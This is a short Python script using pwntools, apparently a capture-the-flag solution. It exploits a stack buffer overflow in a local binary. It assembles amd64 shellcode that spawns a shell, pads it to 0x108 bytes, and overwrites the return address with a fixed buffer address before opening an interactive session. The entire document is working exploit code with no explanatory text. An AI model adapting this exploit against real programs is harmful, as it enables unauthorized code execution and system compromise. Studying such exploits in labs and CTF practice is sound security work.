from pwn import *
context(log_level = 'debug')

q = process("")
shell_ = asm(shellcraft.amd64.sh())
buff = 0x4040A0
payload = shell_.ljust((0x100 + 0x8), b'a') + p64(buff)
q.sendline(payload)
q.interactive()


